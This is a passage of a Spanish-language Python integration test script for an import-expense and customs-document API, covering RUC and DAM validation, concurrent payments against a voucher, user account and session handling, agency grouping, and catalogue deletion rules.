chk("J1", "Tras anular un pago, el gasto conserva el estado de la regla de registro (PARCIAL con saldo USD 0.06) y la liquidación muestra el mismo saldo",
    r_j == [200, 200, 200, 400] and len(pagos_j) == 3 and r_anul.status_code == 200 and gasto(gj).estado_pago == "PARCIAL" and saldo_liq in (0.06, "0.06"),
    f"pagos={len(pagos_j)} anulación={r_anul.status_code} estado={gasto(gj).estado_pago} saldo_liquidación={saldo_liq} (liq {liq.status_code})")


# ==========================================
# K) VALIDACIÓN DE LO QUE SE DIGITA (fase 5)
# ==========================================
print("\n=========== K) VALIDACIÓN DE LO QUE SE DIGITA ===========")
from domain.validaciones import digito_verificador_ruc


def ruc_valido(base10):
    return base10 + str(digito_verificador_ruc(base10))


def mensajes(r):
    detalle = r.json().get("detail")
    return " | ".join(d["msg"] for d in detalle) if isinstance(detalle, list) else str(detalle)


# K1: RUC con dígito verificador incorrecto se rechaza con un mensaje en español
r_k1 = c.post("/importadores/", json={"nombre": "IMP K1", "ruc": "20100047219"}, headers=H["logi"])
r_k1b = c.post("/importadores/", json={"nombre": "IMP K1B", "ruc": " 2010-0047-218 "}, headers=H["logi"])
chk("K1", "RUC: dígito verificador incorrecto -> 422 en español; con espacios/guiones se guarda limpio",
    r_k1.status_code == 422 and "dígito verificador" in mensajes(r_k1) and r_k1b.json().get("ruc") == "20100047218",
    f"{r_k1.status_code} {mensajes(r_k1)[:80]} / {r_k1b.json().get('ruc')}")

# K2: un importador antiguo con RUC fuera de formato se puede renombrar; cambiarle el RUC por uno inválido no
imp_viejo = models.CatImportador(nombre="IMPORTADOR ANTIGUO K2", ruc="123"); db.add(imp_viejo); db.commit()
r_k2a = c.put(f"/importadores/{imp_viejo.id_importador}", json={"nombre": "IMPORTADOR ANTIGUO K2 SAC", "ruc": "123"}, headers=H["logi"])
r_k2b = c.put(f"/importadores/{imp_viejo.id_importador}", json={"ruc": "20999999999"}, headers=H["logi"])
r_k2c = c.put(f"/importadores/{imp_viejo.id_importador}", json={"ruc": ruc_valido("2060000001")}, headers=H["logi"])
chk("K2", "RUC antiguo: editar otro dato no lo exige válido; cambiarlo sí (inválido 422, válido 200)",
    r_k2a.status_code == 200 and r_k2b.status_code == 422 and r_k2c.status_code == 200,
    f"{r_k2a.status_code} / {r_k2b.status_code} {mensajes(r_k2b)[:60]} / {r_k2c.status_code}")

# K3: proveedor del exterior admite su identificación tributaria; uno nacional exige RUC válido
r_k3a = c.post("/proveedores/", json={"nombre": "SHIPPER K3", "ruc": "US-99", "categoria": "INTERNACIONAL"}, headers=H["logi"])
r_k3b = c.post("/proveedores/", json={"nombre": "NACIONAL K3", "ruc": "US-99", "categoria": "NACIONAL"}, headers=H["logi"])
chk("K3", "Proveedor del exterior guarda su identificación libre; nacional con RUC inválido -> 422",
    r_k3a.status_code == 200 and r_k3a.json().get("ruc") == "US-99" and r_k3b.status_code == 422,
    f"{r_k3a.status_code} {r_k3a.json().get('ruc')} / {r_k3b.status_code}")

# K4: N° de DAM normalizado, repetido con mensaje claro, inválido en español
mk4 = mk_maestro("F-K4")
r_k4a = c.post("/dams/", json={"id_maestro": mk4, "numero_de_dam": "118-26-10-77", "canal_control": "VERDE"}, headers=H["logi"])
r_k4b = c.post("/dams/", json={"id_maestro": mk4, "numero_de_dam": "118 2026 10 000077", "canal_control": "VERDE"}, headers=H["logi"])
r_k4c = c.post("/dams/", json={"id_maestro": mk4, "numero_de_dam": "DAM-77", "canal_control": "VERDE"}, headers=H["logi"])
chk("K4", "DAM: '118-26-10-77' se guarda como 118-2026-10-000077; repetida -> 400 con su contenedor; formato inválido -> 422",
    r_k4a.json().get("numero_de_dam") == "118-2026-10-000077" and r_k4b.status_code == 400 and "F-K4" in det(r_k4b)
    and r_k4c.status_code == 422 and "Formato esperado" in mensajes(r_k4c),
    f"{r_k4a.json().get('numero_de_dam')} / {r_k4b.status_code} {det(r_k4b)[:60]} / {r_k4c.status_code}")

# K5: una DAM antigua con otro formato se edita sin tocar su número; cambiarlo exige el formato
dam_vieja = models.DetalleDam(id_maestro=mk4, numero_de_dam="DAM ANTIGUA K5", canal_control="VERDE"); db.add(dam_vieja); db.commit()
r_k5a = c.put(f"/dams/{dam_vieja.id_dam}", json={"numero_de_dam": "DAM ANTIGUA K5", "serie": "S9"}, headers=H["logi"])
r_k5b = c.put(f"/dams/{dam_vieja.id_dam}", json={"numero_de_dam": "118-2026-10-000077"}, headers=H["logi"])
r_k5c = c.put(f"/dams/{dam_vieja.id_dam}", json={"numero_de_dam": "118-2026-10-78"}, headers=H["logi"])
chk("K5", "DAM antigua: editar la serie no exige formato; cambiar el número a uno repetido 400, a uno válido se normaliza",
    r_k5a.status_code == 200 and r_k5b.status_code == 400 and r_k5c.json().get("numero_de_dam") == "118-2026-10-000078",
    f"{r_k5a.status_code} / {r_k5b.status_code} / {r_k5c.json().get('numero_de_dam')}")

# K6: comprobante de proveedor nacional normalizado y validado al crear y al editar; del exterior queda libre
prov_nac = c.post("/proveedores/", json={"nombre": "NACIONAL K6", "ruc": ruc_valido("2060000002")}, headers=H["logi"]).json()
prov_ext = r_k3a.json()
dk6 = mk_dam(mk4, "DAM-K6")
def gasto_k6(proveedor, numero):
    return c.post("/gastos/", json={"id_dam": dk6, "id_concepto": c_otro.id_concepto, "id_proveedor": proveedor["id_proveedor"],
                                     "id_tipo_doc": doc.id_tipo_doc, "monto_original": "10", "numero_documento": numero}, headers=H["logi"])
r_k6a = gasto_k6(prov_nac, " f001 - 5 ")
r_k6b = gasto_k6(prov_nac, "F001123")
r_k6c = gasto_k6(prov_nac, "F001-6")
r_k6d = gasto_k6(prov_ext, "INV-2026/55")
r_k6e = c.put(f"/gastos/{r_k6c.json().get('id_gasto')}", json={"numero_documento": "F001-5"}, headers=H["logi"])
r_k6f = c.put(f"/gastos/{r_k6c.json().get('id_gasto')}", json={"numero_documento": "f001-7"}, headers=H["logi"])
chk("K6", "Comprobante nacional: 'f001 - 5' -> F001-00000005, sin guion 422, editar a uno repetido 400 (antes se aceptaba) y se normaliza al editar; del exterior se guarda tal cual",
    r_k6a.json().get("numero_documento") == "F001-00000005" and r_k6b.status_code == 422
    and r_k6d.json().get("numero_documento") == "INV-2026/55" and r_k6e.status_code == 400
    and r_k6f.json().get("numero_documento") == "F001-00000007",
    f"{r_k6a.json().get('numero_documento')} / {r_k6b.status_code} / {r_k6d.json().get('numero_documento')} / {r_k6e.status_code} / {r_k6f.json().get('numero_documento')}")

# K7: los errores de formato llegan en español y con el nombre del campo en pantalla
r_k7a = c.post("/gastos/", json={"id_dam": dk6, "id_concepto": c_otro.id_concepto, "id_proveedor": prov_ext["id_proveedor"],
                                "id_tipo_doc": doc.id_tipo_doc, "monto_original": "10.123"}, headers=H["logi"])
r_k7b = c.post("/vouchers/", json={"banco_id": banco.id_banco, "id_importador": imp.id_importador, "numero_operacion": "   ",
                                   "monto_total": "abc", "moneda": "USD", "fecha_transferencia": "ayer"}, headers=H["teso"])
chk("K7", "Mensajes 422 en español con el nombre del campo",
    "Monto admite como máximo 2 decimales." in mensajes(r_k7a)
    and "N° de operación: no puede quedar vacío." in mensajes(r_k7b) and "Monto del voucher debe ser un número" in mensajes(r_k7b)
    and "Fecha de transferencia no es una fecha válida" in mensajes(r_k7b),
    f"{mensajes(r_k7a)[:60]} / {mensajes(r_k7b)[:110]}")

# K8: expediente con fechas al revés o factura repetida
r_k8a = c.post("/maestros/", json={"numero_factura": "F-K8", "fecha_embarque": "2026-03-10", "fecha_arribo": "2026-03-01"}, headers=H["logi"])
r_k8b = c.post("/maestros/", json={"numero_factura": " F-K4 "}, headers=H["logi"])
r_k8c = c.put(f"/maestros/{mk4}", json={"fecha_embarque": "2026-03-10", "fecha_arribo": "2026-03-01"}, headers=H["logi"])
chk("K8", "Expediente: arribo antes que embarque -> 422 (al crear y al editar); factura repetida -> 400 con mensaje (antes 500)",
    r_k8a.status_code == 422 and "arribo" in mensajes(r_k8a) and r_k8b.status_code == 400 and "F-K4" in det(r_k8b)
    and r_k8c.status_code == 422,
    f"{r_k8a.status_code} / {r_k8b.status_code} {det(r_k8b)[:50]} / {r_k8c.status_code}")

# ==========================================
# 4. PRUEBA DE CONCURRENCIA REAL (PostgreSQL)
# ==========================================
print("\n=========== D) PRUEBA DE CONCURRENCIA REAL (PostgreSQL) ===========")
v_conc = mk_voucher(1000, num="OP-CONC-01")
id_v_conc = v_conc["id_voucher"]

gastos_conc = []
m_conc = mk_maestro("F-CONC-01")
d_conc = mk_dam(m_conc, "DAM-CONC-01")
for idx in range(20):
    g_id = mk_gasto(d_conc, c_otro.id_concepto, 100, doc_n=f"DOC-CONC-{idx:02d}")
    gastos_conc.append(g_id)

def lanzar_pago_hilo(item):
    idx, gasto_id = item
    client_thread = TestClient(main.app)
    headers_thread = {
        **H["teso"],
        "Idempotency-Key": f"conc-key-{idx:02d}"
    }
    body = {
        "id_gasto": gasto_id,
        "voucher_id": id_v_conc,
        "moneda": "USD",
        "importe": "100.00",
        "tipo_cambio": "1.00",
        "pago_moneda_cruzada": False
    }
    response = client_thread.post("/pagos/", json=body, headers=headers_thread)
    return idx, response.status_code, response.text

with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
    resultados = list(executor.map(lanzar_pago_hilo, enumerate(gastos_conc)))

status_codes = [r[1] for r in resultados]
count_200 = status_codes.count(200)
count_400 = status_codes.count(400)
count_409 = status_codes.count(409)
count_500 = status_codes.count(500)
otros_codes = [sc for sc in status_codes if sc not in (200, 400, 409)]

db.expire_all()
v_final = db.get(models.VoucherBancario, id_v_conc)
saldo_final = v_final.saldo_disponible

pagos_voucher = db.query(models.RegistroPago).filter_by(voucher_id=id_v_conc, estado_registro="ACTIVO").all()
suma_pagos = sum((p.monto_moneda_origen for p in pagos_voucher), Decimal("0.00"))

cond_a = (count_500 == 0)
# Con espera de bloqueo (lock_timeout) los pagos hacen cola: el saldo alcanza para 10 exactos
# y los otros 10 deben fallar por SALDO (400), no por colisión (409).
cond_b = (count_200 == 10 and count_400 == 10 and count_409 == 0)
cond_c = (saldo_final == Decimal("0.00"))
cond_d = (suma_pagos == Decimal("1000.00"))

concurrencia_ok = cond_a and cond_b and cond_c and cond_d
evid_conc = f"200: {count_200}, 400: {count_400}, 409: {count_409}, 500: {count_500}, otros: {otros_codes} | Saldo final: {saldo_final} | Suma debitada: {suma_pagos}"
chk("CONC-01", "Concurrencia real: 20 pagos simultáneos contra voucher de USD 1000", concurrencia_ok, evid_conc)

# ==========================================
# L) CUENTAS DE USUARIO (pantalla de usuarios)
# ==========================================
print("\n=========== L) CUENTAS DE USUARIO ===========")
import jwt as _jwt
from security import ALGORITHM as _ALG, SECRET_KEY as _SK
limiter.enabled = False


def tok_emitido_hace(nombre, segundos=30):
    """Token como el de una sesión abierta hace `segundos` (para probar el cierre de sesiones)."""
    u = db.query(models.Usuario).filter_by(username=nombre).first()
    ahora = datetime.datetime.now(datetime.timezone.utc)
    carga = {"sub": nombre, "id_rol": u.id_rol, "id_usuario": u.id_usuario,
             "iat": ahora - datetime.timedelta(seconds=segundos), "exp": ahora + datetime.timedelta(minutes=30)}
    return {"Authorization": "Bearer " + _jwt.encode(carga, _SK, algorithm=_ALG)}


r_l1a = c.get("/usuarios/", headers=H["admin"])
r_l1b = c.get("/usuarios/", headers=H["teso"])
r_l1c = c.post("/usuarios/", json={"username": "otro.correo", "email": "ADMIN@x.test", "password": "Clave-Segura-1", "id_rol": 2}, headers=H["admin"])
chk("L1", "Solo el Administrador lista usuarios (sin contraseña); un correo ya usado se rechaza (sin importar mayúsculas)",
    r_l1a.status_code == 200 and all("password" not in str(u.keys()) for u in r_l1a.json()) and r_l1b.status_code == 403
    and r_l1c.status_code == 400 and "correo" in det(r_l1c),
    f"{r_l1a.status_code} / {r_l1b.status_code} / {r_l1c.status_code} {det(r_l1c)[:50]}")

id_admin = users["admin"]
r_l2a = c.put(f"/usuarios/{id_admin}", json={"is_active": False}, headers=H["admin"])
r_l2b = c.put(f"/usuarios/{id_admin}", json={"id_rol": 2}, headers=H["admin"])
chk("L2", "El Administrador no puede desactivarse ni quitarse su rol (no se queda el sistema sin administrador)",
    r_l2a.status_code == 400 and "propia cuenta" in det(r_l2a) and r_l2b.status_code == 400,
    f"{r_l2a.status_code} {det(r_l2a)[:40]} / {r_l2b.status_code} {det(r_l2b)[:50]}")

# Un segundo administrador que intenta desactivar al único otro: queda uno activo, sí se puede; el último, no
r_l3 = c.post("/usuarios/", json={"username": "admin2", "email": "admin2@x.test", "password": "Clave-Segura-1", "id_rol": 1}, headers=H["admin"])
H["admin2"] = tok_emitido_hace("admin2")
r_l3a = c.put(f"/usuarios/{id_admin}", json={"is_active": False}, headers=H["admin2"])      # quedan 2 -> se puede
r_l3b = c.put(f"/usuarios/{r_l3.json()['id_usuario']}", json={"id_rol": 2}, headers=H["admin2"])  # a sí mismo -> no
r_l3c = c.get("/usuarios/", headers=H["admin"])                                              # admin desactivado: 401 ya
r_l3d = c.put(f"/usuarios/{id_admin}", json={"is_active": True}, headers=H["admin2"])
chk("L3", "Desactivar a un usuario corta su sesión de inmediato; reactivarlo la devuelve",
    r_l3.status_code == 200 and r_l3a.status_code == 200 and r_l3b.status_code == 400 and r_l3c.status_code == 401
    and r_l3d.status_code == 200 and c.get("/usuarios/", headers=H["admin"]).status_code == 200,
    f"{r_l3.status_code} / {r_l3a.status_code} / {r_l3b.status_code} / {r_l3c.status_code} / {r_l3d.status_code}")

# El cambio de rol rige en la siguiente petición (el rol se lee de la base, no del token)
r_l4 = c.post("/usuarios/", json={"username": "rol.cambia", "email": "rol.cambia@x.test", "password": "Clave-Segura-1", "id_rol": 4}, headers=H["admin"])
H["rolc"] = tok_emitido_hace("rol.cambia")
r_l4a = c.post("/maestros/", json={"numero_factura": "F-L4-A"}, headers=H["rolc"])
c.put(f"/usuarios/{r_l4.json()['id_usuario']}", json={"id_rol": 2}, headers=H["admin"])
r_l4b = c.post("/maestros/", json={"numero_factura": "F-L4-B"}, headers=H["rolc"])
chk("L4", "Cambiar el rol rige de inmediato: como Auditoría no crea expedientes (403); como Logística sí (200)",
    r_l4a.status_code == 403 and r_l4b.status_code == 200, f"{r_l4a.status_code} / {r_l4b.status_code}")

# Restablecer la contraseña cierra las sesiones abiertas con la anterior
id_rolc = r_l4.json()["id_usuario"]
sesion_vieja = tok_emitido_hace("rol.cambia")
r_l5a = c.put(f"/usuarios/{id_rolc}/clave", json={"password": "corta"}, headers=H["admin"])
r_l5b = c.put(f"/usuarios/{id_rolc}/clave", json={"password": "Nueva-Clave-22"}, headers=H["admin"])
r_l5c = c.get("/maestros/", headers=sesion_vieja)
r_l5d = c.post("/login", data={"username": "rol.cambia", "password": "Nueva-Clave-22"}, headers={"X-Auth-Mode": "bearer"})
chk("L5", "Restablecer contraseña: exige contraseña segura, cierra la sesión anterior (401) y la nueva permite entrar",
    r_l5a.status_code == 422 and r_l5b.status_code == 200 and r_l5c.status_code == 401 and "contraseña cambió" in det(r_l5c)
    and r_l5d.status_code == 200,
    f"{r_l5a.status_code} / {r_l5b.status_code} / {r_l5c.status_code} {det(r_l5c)[:40]} / login {r_l5d.status_code}")

# Cambio de la contraseña propia
propia = {"Authorization": f"Bearer {r_l5d.json().get('access_token')}"}
time.sleep(1.1)   # la nueva marca de cambio debe quedar después de la emisión de esta sesión
r_l6a = c.put("/usuarios/me/clave", json={"clave_actual": "equivocada", "clave_nueva": "Otra-Clave-333"}, headers=propia)
r_l6b = c.put("/usuarios/me/clave", json={"clave_actual": "Nueva-Clave-22", "clave_nueva": "Nueva-Clave-22"}, headers=propia)
r_l6c = c.put("/usuarios/me/clave", json={"clave_actual": "Nueva-Clave-22", "clave_nueva": "Otra-Clave-333"}, headers=propia)
r_l6d = c.get("/maestros/", headers=propia)
chk("L6", "Contraseña propia: exige la actual y una distinta; al cambiarla la sesión se cierra para entrar con la nueva",
    r_l6a.status_code == 400 and r_l6b.status_code == 400 and r_l6c.status_code == 200 and r_l6d.status_code == 401,
    f"{r_l6a.status_code} / {r_l6b.status_code} / {r_l6c.status_code} / {r_l6d.status_code}")
limiter.enabled = True

# ==========================================
# M) C.D.A. EN LOS GASTOS DEL ESTADO
# ==========================================
print("\n=========== M) C.D.A. EN LOS GASTOS DEL ESTADO ===========")
m_m = mk_maestro("F-M1"); d_m = mk_dam(m_m, "DAM-M1")
dam_m = db.get(models.DetalleDam, d_m).numero_de_dam              # 118-2026-10-0000NN
aduana_m, anio_m, reg_m, num_m = dam_m.split("-")
def gasto_estado(concepto, numero):
    return c.post("/gastos/", json={"id_dam": d_m, "id_concepto": concepto, "id_proveedor": prov.id_proveedor,
                                     "id_tipo_doc": doc.id_tipo_doc, "monto_original": "50", "numero_documento": numero}, headers=H["logi"])
cda_m = f"{aduana_m}-{anio_m}-{reg_m}-{num_m}-25-4-01"             # escrito con año de 4 dígitos
r_m1a = gasto_estado(c_perc.id_concepto, cda_m)
r_m1b = gasto_estado(c_trib.id_concepto, "F001-5")
r_m1c = gasto_estado(c_otro.id_concepto, "L/C 118-2026-382310")    # flete con proveedor del Estado: texto libre
chk("M1", "Gasto del Estado: el C.D.A. se guarda como lo imprime SUNAT (año de 2 dígitos); un tributo con comprobante -> 422; un concepto sin clase aduanera no exige C.D.A.",
    r_m1a.json().get("numero_documento") == f"{aduana_m}-{anio_m[2:]}-{reg_m}-{num_m}-25-4-01" and r_m1b.status_code == 422
    and "C.D.A." in str(r_m1b.json().get("detail")) and r_m1c.status_code == 200,
    f"{r_m1a.json().get('numero_documento')} / {r_m1b.status_code} / {r_m1c.status_code}")

r_m2 = gasto_estado(c_perc.id_concepto, f"{aduana_m} {anio_m[2:]} {reg_m} {num_m} 25 4 01")
chk("M2", "El mismo C.D.A. escrito de otra forma es el mismo documento: el candado anti-duplicados lo rechaza",
    r_m2.status_code == 400 and "Duplicidad" in det(r_m2), f"{r_m2.status_code} {det(r_m2)[:60]}")

# ==========================================
# N) MENSAJE CLARO CUANDO UN RUC O NOMBRE YA EXISTE
# ==========================================
print("\n=========== N) RUC O NOMBRE YA REGISTRADO ===========")
r_n0 = c.post("/proveedores/", json={"nombre": "PROVEEDOR N1", "ruc": "20616053702"}, headers=H["logi"])
c.delete(f"/proveedores/{r_n0.json().get('id_proveedor')}", headers=H["logi"])          # baja lógica
r_n1 = c.post("/proveedores/", json={"nombre": "OTRO NOMBRE N1", "ruc": "20616053702"}, headers=H["logi"])
chk("N1", "Un RUC ya registrado (aunque esté desactivado) se informa con el nombre del registro y cómo restaurarlo",
    r_n0.status_code == 200 and r_n1.status_code == 400 and "PROVEEDOR N1" in det(r_n1) and "DESACTIVADO" in str(r_n1.json().get("detail")),
    f"{r_n0.status_code} / {r_n1.status_code} {det(r_n1)}")

# ==========================================
# O) AGENCIAS DE ADUANA COMO GRUPOS DE RUC
# ==========================================
print("\n=========== O) AGENCIAS COMO GRUPOS DE RUC ===========")
r_o0 = c.post("/agentes/", json={"nombre": "AGENCIA O GRUPO"}, headers=H["logi"])
r_o0b = c.post("/agentes/", json={"nombre": "AGENCIA O OTRA"}, headers=H["logi"])
id_ag_o, id_ag_o2 = r_o0.json().get("id_agente"), r_o0b.json().get("id_agente")
p_o1 = c.post("/proveedores/", json={"nombre": "AGENCIA O SAC", "ruc": ruc_valido("2061000001")}, headers=H["logi"]).json()
p_o2 = c.post("/proveedores/", json={"nombre": "AGENCIA O LOGISTICA SAC", "ruc": ruc_valido("2061000002")}, headers=H["logi"]).json()
p_o3 = c.post("/proveedores/", json={"nombre": "PROVEEDOR O SIN RUC"}, headers=H["logi"]).json()
r_o1a = c.put(f"/agentes/{id_ag_o}/rucs/{p_o1['id_proveedor']}", headers=H["logi"])
r_o1b = c.put(f"/agentes/{id_ag_o}/rucs/{p_o2['id_proveedor']}", headers=H["logi"])
r_o1c = c.get(f"/agentes/{id_ag_o}/rucs", headers=H["audi"])
r_o1d = c.put(f"/agentes/{id_ag_o2}/rucs/{p_o1['id_proveedor']}", headers=H["logi"])      # ya es de otra agencia
r_o1e = c.put(f"/agentes/{id_ag_o}/rucs/{p_o3['id_proveedor']}", headers=H["logi"])       # sin RUC
r_o1f = c.put(f"/agentes/{id_ag_o}/rucs/{p_o2['id_proveedor']}", headers=H["audi"])       # Auditoría no escribe
chk("O1", "Una agencia agrupa varios RUC (proveedores); un RUC no puede estar en dos agencias ni se agrega un proveedor sin RUC; Auditoría solo lee",
    r_o0.status_code == 200 and r_o1a.status_code == 200 and r_o1b.status_code == 200
    and sorted(x["nombre"] for x in r_o1c.json()) == ["AGENCIA O LOGISTICA SAC", "AGENCIA O SAC"]
    and r_o1d.status_code == 400 and "AGENCIA O GRUPO" in det(r_o1d) and r_o1e.status_code == 400 and r_o1f.status_code == 403,
    f"{r_o1a.status_code}/{r_o1b.status_code} {len(r_o1c.json())} / {r_o1d.status_code} {det(r_o1d)[:50]} / {r_o1e.status_code} / {r_o1f.status_code}")

r_o2a = c.delete(f"/agentes/{id_ag_o}/rucs/{p_o2['id_proveedor']}", headers=H["logi"])
r_o2b = c.delete(f"/agentes/{id_ag_o2}/rucs/{p_o1['id_proveedor']}", headers=H["logi"])   # no es de esa agencia
prov_o2 = next((x for x in c.get("/proveedores/", headers=H["logi"]).json() if x["id_proveedor"] == p_o2["id_proveedor"]), None)
m_o = c.post("/maestros/", json={"numero_factura": "F-O2", "id_agente": id_ag_o}, headers=H["logi"]).json()
lookup_o = next((x for x in c.get("/maestros/lookup", headers=H["logi"]).json() if x["id_maestro"] == m_o.get("id_maestro")), {})
chk("O2", "Quitar un RUC del grupo no borra el proveedor; el expediente informa su agencia (para ordenar los RUC al registrar gastos)",
    r_o2a.status_code == 200 and prov_o2 is not None and prov_o2["id_agente"] is None and r_o2b.status_code == 400
    and lookup_o.get("id_agente") == id_ag_o,
    f"{r_o2a.status_code} / proveedor={prov_o2 and prov_o2['id_agente']} / {r_o2b.status_code} / lookup={lookup_o.get('id_agente')}")

# ==========================================
# P) BORRAR UN CATÁLOGO EN USO NUNCA DEJA HUÉRFANOS (caso real: proveedor SUNAT borrado con gastos)
# ==========================================
print("\n=========== P) BORRADO DE CATÁLOGOS EN USO ===========")
prov_p = c.post("/proveedores/", json={"nombre": "PROVEEDOR P1", "ruc": ruc_valido("2062000001")}, headers=H["logi"]).json()
conc_p = c.post("/conceptos/", json={"nombre": "CONCEPTO P1"}, headers=H["admin"]).json()
doc_p = c.post("/tipos-documento/", json={"nombre_documento": "DOC P1", "multiplicador_financiero": 1}, headers=H["admin"]).json()
m_p = mk_maestro("F-P1"); d_p = mk_dam(m_p, "DAM-P1")
g_p = c.post("/gastos/", json={"id_dam": d_p, "id_concepto": conc_p["id_concepto"], "id_proveedor": prov_p["id_proveedor"],
                               "id_tipo_doc": doc_p["id_tipo_doc"], "monto_original": "40"}, headers=H["logi"]).json()["id_gasto"]
c.delete(f"/proveedores/{prov_p['id_proveedor']}", headers=H["logi"])                  # baja lógica, como en el caso real
r_p1a = c.delete(f"/proveedores/{prov_p['id_proveedor']}/fisico", headers=H["admin"])
r_p1b = c.delete(f"/conceptos/{conc_p['id_concepto']}/fisico", headers=H["admin"])
r_p1c = c.delete(f"/tipos-documento/{doc_p['id_tipo_doc']}/fisico", headers=H["admin"])
g_p_bd = gasto(g_p)
chk("P1", "Borrar definitivamente un proveedor, concepto o tipo de documento usado por un gasto se rechaza y el gasto conserva sus datos (antes quedaban en NULL)",
    r_p1a.status_code == 400 and r_p1b.status_code == 400 and r_p1c.status_code == 400
    and g_p_bd.id_proveedor == prov_p["id_proveedor"] and g_p_bd.id_concepto == conc_p["id_concepto"] and g_p_bd.id_tipo_doc == doc_p["id_tipo_doc"],
    f"{r_p1a.status_code}/{r_p1b.status_code}/{r_p1c.status_code} proveedor={g_p_bd.id_proveedor} concepto={g_p_bd.id_concepto} doc={g_p_bd.id_tipo_doc}")

# Gasto que ya quedó sin proveedor (como los de la DAM #8): las listas no se caen y se puede eliminar
from sqlalchemy import text as _texto
db.execute(_texto("UPDATE registro_gastos SET id_proveedor = NULL WHERE id_gasto = :g"), {"g": g_p}); db.commit()
r_p2a = c.get("/gastos/", params={"search": num_dam("DAM-P1")}, headers=H["logi"])
r_p2b = c.get(f"/maestros/{m_p}/liquidacion-gastos", headers=H["logi"])
r_p2c = c.get("/gastos/exportar", params={"search": num_dam("DAM-P1")}, headers=H["audi"])
r_p2d = c.request("DELETE", f"/gastos/{g_p}?forzar_reversion_pagos=true", json={"motivo": "Prueba P2: gasto sin proveedor"}, headers=H["logi"])
r_p2e = c.request("DELETE", f"/dams/{d_p}", json={"motivo": "Prueba P2: DAM sin gastos"}, headers=H["logi"])
chk("P2", "Un gasto que perdió su proveedor no tumba las listas (gastos, liquidación, Excel) y se puede eliminar, y luego su DAM",
    r_p2a.status_code == 200 and len(r_p2a.json().get("data", [])) == 1 and r_p2b.status_code == 200 and r_p2c.status_code == 200
    and r_p2d.status_code == 200 and r_p2e.status_code == 200,
    f"lista={r_p2a.status_code} liquidación={r_p2b.status_code} excel={r_p2c.status_code} borrar gasto={r_p2d.status_code} {det(r_p2d)[:40]} borrar DAM={r_p2e.status_code} {det(r_p2e)[:40]}")

# ==========================================
# Q) DOCUMENTO DE COBRANZA (número libre) Y FECHA DE EMISIÓN
# ==========================================
print("\n=========== Q) DOCUMENTO DE COBRANZA Y FECHA DE EMISIÓN ===========")
tipo_cob = c.post("/tipos-documento/", json={"nombre_documento": "DOC COBRANZA Q1", "multiplicador_financiero": 1, "exige_formato_comprobante": False}, headers=H["admin"]).json()
prov_q = c.post("/proveedores/", json={"nombre": "NAVIERA Q1 SAC", "ruc": ruc_valido("2063000001")}, headers=H["logi"]).json()   # proveedor NACIONAL
m_q = mk_maestro("F-Q1"); d_q = mk_dam(m_q, "DAM-Q1")
def gasto_q(tipo, numero, **extra):
    return c.post("/gastos/", json={"id_dam": d_q, "id_concepto": c_otro.id_concepto, "id_proveedor": prov_q["id_proveedor"],
                                     "id_tipo_doc": tipo, "monto_original": "87", "moneda": "USD", "numero_documento": numero, **extra}, headers=H["logi"])
r_q1a = gasto_q(tipo_cob["id_tipo_doc"], " LIMA261100260 ")
r_q1b = gasto_q(doc.id_tipo_doc, "LIMA261100261")                       # FACTURA sigue exigiendo SERIE-NÚMERO
r_q1c = gasto_q(doc.id_tipo_doc, "F001-9")
r_q1d = c.put(f"/gastos/{r_q1c.json().get('id_gasto')}", json={"id_tipo_doc": tipo_cob["id_tipo_doc"], "numero_documento": "LIMA261100262"}, headers=H["logi"])
chk("Q1", "Documento de cobranza (tipo de número libre): acepta LIMA261100260 aunque el proveedor sea nacional; la factura sigue exigiendo SERIE-NÚMERO; se puede cambiar de tipo al editar",
    r_q1a.status_code == 200 and r_q1a.json().get("numero_documento") == "LIMA261100260" and r_q1b.status_code == 422
    and r_q1c.status_code == 200 and r_q1d.status_code == 200 and r_q1d.json().get("numero_documento") == "LIMA261100262",
    f"{r_q1a.status_code} {r_q1a.json().get('numero_documento')} / {r_q1b.status_code} / {r_q1c.status_code} / {r_q1d.status_code}")

# Fecha de emisión y antigüedad de la deuda
hoy_q = datetime.date.today()
g_viejo = gasto_q(doc.id_tipo_doc, "F009-1", fecha_emision=str(hoy_q - datetime.timedelta(days=40))).json()
g_medio = gasto_q(doc.id_tipo_doc, "F009-2", fecha_emision=str(hoy_q - datetime.timedelta(days=15))).json()
g_nuevo = gasto_q(doc.id_tipo_doc, "F009-3", fecha_emision=str(hoy_q - datetime.timedelta(days=2))).json()
g_pagado_q = gasto_q(doc.id_tipo_doc, "F009-4", fecha_emision=str(hoy_q - datetime.timedelta(days=60))).json()
v_q = mk_voucher(200, num="OP-Q1"); pagar2(g_pagado_q["id_gasto"], v_q["id_voucher"], 87, "USD")
def ids_antiguedad(tramo):
    r = c.get("/gastos/", params={"antiguedad": tramo, "limit": 100}, headers=H["logi"])
    return {g["id_gasto"] for g in r.json().get("data", [])}, r.status_code
mas30, s1 = ids_antiguedad("MAS_DE_30_DIAS"); medio, s2 = ids_antiguedad("DE_8_A_30_DIAS"); hasta7, s3 = ids_antiguedad("HASTA_7_DIAS")
r_q2e = c.get("/gastos/", params={"antiguedad": "VENCIDOS"}, headers=H["logi"])
chk("Q2", "Fecha de emisión se guarda y filtra la antigüedad de la deuda pendiente (más de 30 / 8 a 30 / hasta 7 días); lo pagado no cuenta; valor inválido -> 422",
    g_viejo["fecha_emision"] == str(hoy_q - datetime.timedelta(days=40)) and g_viejo["id_gasto"] in mas30 and g_viejo["id_gasto"] not in medio
    and g_medio["id_gasto"] in medio and g_nuevo["id_gasto"] in hasta7 and g_pagado_q["id_gasto"] not in mas30
    and (s1, s2, s3) == (200, 200, 200) and r_q2e.status_code == 422,
    f"viejo en +30={g_viejo['id_gasto'] in mas30} medio={g_medio['id_gasto'] in medio} nuevo={g_nuevo['id_gasto'] in hasta7} pagado fuera={g_pagado_q['id_gasto'] not in mas30} / inválido={r_q2e.status_code}")

r_q3 = c.get("/reportes/analytics-cockpit", headers=H["admin"])
sem = (r_q3.json() or {}).get("semaforo_tesoreria", {}).get("usd", {}) if r_q3.status_code == 200 else {}
chk("Q3", "El semáforo de Tesorería informa la deuda por antigüedad desde la emisión (tres tramos y total)",
    r_q3.status_code == 200 and {"HASTA_7_DIAS", "DE_8_A_30_DIAS", "MAS_DE_30_DIAS", "total_deuda"} <= set(sem)
    and float(sem.get("MAS_DE_30_DIAS", 0)) >= 87 and float(sem.get("total_deuda", 0)) >= float(sem.get("MAS_DE_30_DIAS", 0)),
    f"{r_q3.status_code} {sem}")

# ==========================================
# Z) CIFRAS: EXCEL DE GASTOS, ESTADO DE CUENTA, AVANCE DE PAGOS Y FECHA FINAL DE REPORTES
# ==========================================
